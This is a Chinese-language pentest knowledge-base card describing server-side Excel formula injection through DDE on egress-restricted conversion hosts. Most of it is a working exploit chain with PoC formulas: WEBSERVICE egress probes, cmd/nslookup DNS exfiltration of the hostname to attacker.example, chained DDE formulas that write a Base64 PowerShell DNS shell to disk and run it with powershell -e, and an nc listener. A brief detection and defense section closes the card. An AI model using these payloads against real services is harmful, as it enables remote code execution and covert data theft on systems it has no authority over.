---
id: web-generic-spreadsheet-formula-injection-server-side-dde-egress-restricted-dns-channel
title: 出网受限的服务器端 DDE 公式利用：WEBSERVICE 摸出口（HTTP/HTTPS 不通、DNS 通）→ DDE 的 cmd 调 hostname/nslookup 打 DNS 外带 → PowerShell DNS 交互 shell；DDE 255 字符上限用链式公式 =cmd|…!A0 + cmd|…!A0 分块 echo 写 Base64 文件再 powershell -e，INFO/CELL 公式找可写目录
type: scenario
domain: web
path: web/generic
technique: server-side-dde-egress-probe-webservice-dns-shell-chained-command
tags:
- web
- formula-injection
- dde
- server-side
- webservice
- dns-exfil
- dns-shell
- egress-restriction
- chained-formula
- excel
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1450
  verified_at: '2026-12-21T02:43:58+08:00'
  notes: 已对照原文核对：WEBSERVICE 探出口（HTTP/HTTPS 无响应、DNS 有查询）、hostname/nslookup DNS 外带与图 03 nc -vulp 53 截图一致、powershell nslookup 验证、DDE 255 字符上限用链式公式分块 echo 写 Base64 文件后 powershell -e、INFO/CELL 找可写目录，均与原文一致；未复跑。
url: /docs/web/generic/web-generic-spreadsheet-formula-injection-server-side-dde-egress-restricted-dns-channel/
draft: false
kb_aliases:
- WEBSERVICE 探出口
- DDE nslookup DNS 外带
- DDE 255 字符 限制 链式公式
- 链式 DDE 分块 echo 写盘
- DNS shell 公式注入
- INFO CELL 公式 找可写目录
- 出网受限 DDE 利用
- DNS-only 公式注入 通道
---

## 一句话结论

服务器端 Excel 转图片的转换主机带 TCP 出口防护时：先用 WEBSERVICE 公式摸出口——`=WEBSERVICE("http://<attacker>")`/`https://` 都没有 HTTP 响应，但 `=WEBSERVICE("http://<dns域>")` 收到 DNS 查询，说明 HTTP(S) 被封、DNS 放行；于是改用 DDE 公式 `=CMD|'/c ... nslookup <数据>.<attacker域>'|!A0` 在 cmd 里用 `hostname` 等拼子域打 DNS 外带，再用 `powershell nslookup …` 搭 PowerShell DNS 交互 shell；单条 DDE 公式有 255 字符常量上限，就用链式公式（多个 `=cmd|…!A0` 以 `+` 相连）分块 `echo|set /p="…"` 把 Base64 载荷写进磁盘文件（先 `>` 后 `>>`），末段 `powershell -c "$a=Get-Content <文件>;powershell -e $a"` 执行；并用 INFO/CELL 公式找当前目录与承载表格所在的可写目录。

## 原理

- **WEBSERVICE 当出口探针**：`=WEBSERVICE(url)` 由 Excel 按公式发起请求。转换主机若有 TCP 出口防护，HTTP/HTTPS 没有响应；但 URL 主机名仍需 DNS 解析，所以 DNS 查询能到达攻击者——「HTTP 不通、DNS 通」就此确定可用的外带/控制通道。
- **DDE + nslookup 的 DNS 外带**：
  - `=CMD|'/c for /f "delims=" %a in ('hostname') do nslookup %a.attacker.example'|!A0`：DDE 调 cmd，取 `hostname` 作为子域做 nslookup，攻击者 DNS 侧（`nc -vulp 53` 或自建权威 DNS）收到带主机名的查询；
  - `=CMD|'/c powershell nslookup dnstest.17.attacker.example'|!A1`：确认主机有 PowerShell 且能由 DDE 调起，可进一步把命令编进子域、指令放 DNS 应答，组成 PowerShell DNS 交互 shell（开源 DNS shell 的思路）。
- **DDE 公式 255 字符常量上限 → 链式公式**：DDE 公式对常量长度有限制（255 字符），整段 Base64 载荷放不进一条公式；解法是把多个 DDE 公式单元格用 `+` 连成链：
  - 第一段 `cmd|'/C echo|set /p="<base64 片段>" > <文件>`（写入）
  - 后续段 `cmd|'/C echo|set /p="<base64 片段>" >> <文件>`（追加）
  - 末段 `cmd|'/C powershell -c "$a=Get-Content <文件>;powershell -e $a"`——`-e` 即 `-EncodedCommand`，执行拼好的 Base64 PowerShell 脚本（也可用 `certutil.exe` 解码）。
- **INFO/CELL 找可写目录**：`=INFO("directory")` 返回当前工作目录，`=CELL("filename")` 返回承载该公式的文件完整路径（正在被转换的表格）——由此确定可写目录（文中落盘到转换组件的 Temp 目录，如 `C:\ProgramData\<converter>\Temp\a.enc`）。
- **为什么是 DNS**：企业出口过滤常只放行 DNS 解析，DNS 通道成为受限服务器上 DDE 命令执行后最稳的外带与交互方式。

## 触发条件

- 与服务器端公式注入 DDE 相同的入口：应用把上传的 XLS*/CSV 交给服务端 Excel 求值（转图片/转换等，无交互自动化上下文）。
- 转换主机 TCP 出口受限（HTTP/HTTPS 无响应），但 DNS 能解析/外发。
- 转换主机有 cmd 与 PowerShell（`powershell nslookup …` 验证）且存在可写目录；DDE 公式可执行（未禁用）。
- 攻击者控制一个权威 DNS 域并监听 53 端口。

## 利用步骤

1. 摸出口：上传 `=WEBSERVICE("http://attacker.example")`、`=WEBSERVICE("https://attacker.example")`（无 HTTP 到达）；再传 `=WEBSERVICE("http://dns.attacker.example")`（DNS 收到查询）。
2. 验证 DDE + DNS 外带：`=CMD|'/c for /f "delims=" %a in ('hostname') do nslookup %a.attacker.example'|!A0`，攻击者 DNS 侧看到查询。
3. 验证 PowerShell：`=CMD|'/c powershell nslookup dnstest.17.attacker.example'|!A1`。
4. 找目录：`=INFO("directory")`、`=CELL("filename")`。
5. 把 Base64 的 PowerShell DNS shell 用链式 DDE 公式分块写入文件（首段 `>`、后续 `>>`，每段控制在 255 字符约束内）。
6. 最后一段 DDE 调 `powershell -e $a` 启动；之后通过 DNS 查询/应答与 shell 交互。

## PoC

```text
# 1) 出口探测
=WEBSERVICE("http://attacker.example")
=WEBSERVICE("https://attacker.example")
=WEBSERVICE("http://dns.attacker.example")

# 2) DDE + DNS：hostname 外带；验证 PowerShell
=CMD|'/c for /f "delims=" %a in ('hostname') do nslookup %a.attacker.example'|!A0
=CMD|'/c powershell nslookup dnstest.17.attacker.example'|!A1

# 3) 找可写目录
=INFO("directory")
=CELL("filename")
```

```text
# 4) 链式 DDE：分块 echo 写 Base64 到文件（每段 ≤255 字符），末段执行
=cmd|'/C echo|set /p="<base64 片段1>" > C:\ProgramData\<converter>\Temp\a.enc'!A0
+cmd|'/C echo|set /p="<base64 片段2>" >> C:\ProgramData\<converter>\Temp\a.enc'!A0
+...（省略多段）...
+cmd|'/C powershell -c "$a=Get-Content C:\ProgramData\<converter>\Temp\a.enc;powershell -e $a"'!A0
```

```bash
# 攻击者 DNS 侧：监听 53 收查询（或自建权威 DNS 看日志）
nc -vulp 53
```

## 变体与关联

- 变体：只做外带（一发）时不必建 DNS shell，直接用 DDE 的 cmd 把值拼子域 nslookup 即可；交互则用 PowerShell + nslookup 的 DNS shell。
- 关联：本卡是 `web-generic-spreadsheet-formula-injection-server-side-dde-rce-imds`（服务器端公式注入 DDE RCE，出网正常时直接用 web_delivery 拿 shell 后打云元数据）在「TCP 出网被封」环境下的落地变体；链式 DDE 公式绕 255 字符上限的写法同样适用于客户端 DDE 场景。
- 关联：DNS-only 出口环境的通用隐蔽通道（dnscat2/iodine 等）在 `pentest/c2` 有卡；本卡是把公式注入/DDE 接到 DNS 通道的具体桥法。
- 边界：依赖转换主机有 `nslookup` 和 PowerShell、内网 DNS 允许递归/转发；若 DNS 也不可外发则本链不成立。

## 检测与防御

- **检测**：上传文档里出现 `WEBSERVICE(`、`cmd|`、`nslookup`、`INFO(`、`CELL(` 等公式/命令串；转换主机出现 Excel → cmd.exe → nslookup/powershell 的进程链；大量随机长标签子域、高频、指向同一域的 DNS 查询（DNS 日志关联）；转换任务异常延迟。
- **防御**：同服务器端公式注入 RCE 的加固（禁用 DDE、转换前清洗/扫描公式、沙箱化转换并禁止元数据访问）；出口侧默认拒绝出站（含 DNS 仅放行内网解析器）、内网 DNS 只转发白名单域并记录日志；限制转换主机中的 PowerShell（约束语言模式/AppLocker）与可写目录；不把 Excel 自动化主机放在内网深处。
